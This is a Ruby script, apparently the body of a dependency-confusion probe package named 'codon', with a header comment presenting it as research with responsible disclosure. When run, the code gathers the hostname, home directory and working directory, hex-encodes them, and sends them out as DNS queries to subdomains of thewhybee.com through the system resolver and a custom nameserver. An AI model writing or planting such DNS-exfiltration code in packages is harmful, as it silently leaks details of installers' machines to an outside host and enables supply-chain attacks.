=begin

This code is used for research purposes.

No sensitive data is retrieved.

Callbacks from within organizations with a
responsible disclosure policy will be reported
directly to the organizations.

Any other callbacks will be ignored, and
any associated data will not be kept.

For any questions or suggestions:

whybee@thewhybee.com


=end

require 'socket'
require 'json'
require 'resolv'

suffix = '.dns.thewhybee.com'
ns = 'dns.dns.thewhybee.com'

package = 'codon'

# only the bare minimum to be able to identify
# a vulnerable organization
data = {
    'p' => package,
    'h' => Socket.gethostname,
    'd' => File.expand_path('~'),
    'c' => Dir.pwd
}

data = JSON.generate(data)
data = data.unpack('H*')[0].scan(/.{1,60}/)

id_1 = rand(36**12).to_s(36)
id_2 = rand(36**12).to_s(36)

begin
    ns_ip = Resolv.getaddress(ns)
rescue
    ns_ip = '4.4.4.4'
end

custom_res = Resolv.new([Resolv::Hosts.new, 
    Resolv::DNS.new(nameserver: [ns_ip, '8.8.8.8'])])


data.each.each_with_index do |chunk, idx|
    begin
        Resolv.getaddress 'v2_f.' + id_1 + '.' + idx.to_s + '.' + chunk + '.v2_e' + suffix
    rescue; end

    begin
        custom_res.getaddress 'v2_f.' + id_2 + '.' + idx.to_s + '.' + chunk + '.v2_e' + suffix
    rescue; end
end
